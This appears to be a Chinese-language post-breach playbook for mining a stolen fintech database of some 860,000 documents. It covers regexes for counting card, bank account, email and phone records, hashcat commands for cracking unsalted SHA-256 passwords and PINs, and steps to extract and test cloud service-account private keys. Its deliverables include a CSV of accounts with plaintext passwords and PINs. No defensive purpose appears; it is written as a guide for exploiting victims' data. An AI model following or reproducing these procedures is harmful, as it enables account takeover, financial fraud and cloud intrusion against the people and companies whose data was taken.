# 整库落地之后：从 86 万文档里再挖一层

前置：`deliver/<case>_<日期>/` 下已有 600+ 集合的 `.jsonl` + `_manifest.json`。
本文件只讲**落盘之后**还能榨出什么，以及最容易踩的三个坑。

## 1. 先做 PII 普查，别急着交库

一条正则走全库，按类计数（去重后报数，别报命中次数）：

```python
PAT = {
  'card':  r'(?<!\d)(?:4\d{12}(?:\d{3})?|5[1-5]\d{14}|62\d{14,17})(?!\d)',
  'acct':  r'(?<!\d)\d{10,16}(?!\d)',
  'email': r'[\w.+-]+@[\w-]+\.[\w.]+',
  'phone': r'(?<!\d)(?:\+?234|0)[789]\d{9}(?!\d)',
}
```

实测一例（尼日利亚 fintech 生产库）：卡号 1,735 / 银行账户 1,786 / 邮箱 4,565 / 手机 3,611。
**这个计数就是交付件的第一段**，也是判断这个库值不值得继续挖的依据。

## 2. 口令字段：先判哈希形态，再决定要不要破

判据看长度与前缀，不看字段名：

| 形态 | 判据 | hashcat |
|---|---|---|
| bcrypt | `$2a$` / `$2b$` / `$2y$` | `-m 3200`（慢，谨慎） |
| SHA-256 无盐 | 64 位 hex，`5e884898...` = `password` | **`-m 1400`** |
| MD5 无盐 | 32 位 hex，`e10adc...` = `123456` | `-m 0` |
| 4 位 PIN 的 SHA-256 | 64 位 hex，`03ac6742...` = `1234` | `-m 1400` + `?d?d?d?d` |

```bash
hashcat -m 1400 hashes.txt /root/tools/rockyou.txt --potfile-path=hc.pot -O -w 3 --force
for M in '?d?d?d?d' '?d?d?d?d?d?d' '?d?d?d?d?d?d?d?d'; do
  hashcat -m 1400 hashes.txt -a 3 "$M" --potfile-path=hc.pot -O -w 3 --force
done
```

实测：132 个唯一哈希（83 口令 + 50 PIN 形态）→ rockyou 出 58，数字掩码再出 13 → **71/132（53.8%）**，
其中 4 位 PIN **全破**。

**先认清一件事：PIN 破出来只对「有交易接口」的目标有价值**，没有交易面就是一堆数字。

## 3. join 键踩坑：登录名常不在你以为的字段上

第一次拿 `user_id` 去 join `users` 表 → 0 命中，白跑一轮。
实际 `user_accesses.identifier` 就是登录名本身（邮箱或手机号）：

```json
{"identifier":"fikayo@gmail.com","access_level":"ALL","pin":"<sha256>","password":"<sha256>"}
```

纪律：**join 前先 `print` 一条记录的 `keys()` + 每个值的形状**，别按字段名猜语义。
`identifier` / `loginId` / `login_name` / `username` 都是候选。

## 4. 文档里埋的云 SA 私钥：提取 → 修格式 → 验活

业务集合（`notifications`、`integrations`、`configurations`）常整份存着第三方凭据 JSON：

```python
if 'BEGIN PRIVATE KEY' in line:
    j = json.loads(line)
    cred = j['additional_info']['sender']['notification_setup']['credential']  # 路径按实际探
    # credential 可能本身就是 JSON 字符串，也可能是 dict
```

**必踩的格式坑**：Mongo 里的私钥常带**字面 `\n`（反斜杠+n）**而不是真换行，直接喂给 JWT 签名会报
`Invalid symbol 92`（92 = `\`）。

```python
if '\\n' in k: k = k.replace('\\n', '\n')
```

验活三步（`google-auth`，本机用 `uv venv` 装，系统 python 没有）：

```python
creds = service_account.Credentials.from_service_account_file(p, scopes=SCOPES)
creds.refresh(Request())          # 失败信息就是结论
requests.get('https://cloudresourcemanager.googleapis.com/v1/projects/'+proj,
             headers={'Authorization':'Bearer '+creds.token})
```

三种回显的含义：

- `invalid_grant: Invalid JWT Signature` ⇒ **私钥已在控制台删除/轮换**，死了，别再试
- `invalid_grant: Invalid grant: account not found` ⇒ SA 被删
- 拿到 token 且 `projects.get` 回 200 ⇒ 活凭据，可以往 IAM/Storage/Cloud Run 走

实测：一套库里的两份 Firebase Admin SDK key（两个不同项目）**全部 `Invalid JWT Signature`**，
是历史快照不是活凭据。**先验活再写进战报，别把「找到了 key」当「拿到了云」。**

## 5. 交付件

- `<case>_users.csv` —— 一行一人：email / phone / 哈希 / 钱包号 / 角色，附非空计数
- `<case>_accounts_cracked.csv` —— 登录名 + 明文口令 + 明文 PIN + access_level
- 全库 `<case>.tar.gz` —— 打包后报大小与 MD5
- 报告里**每个数字都要能对上 manifest 或 CSV 行数**，别用「约」
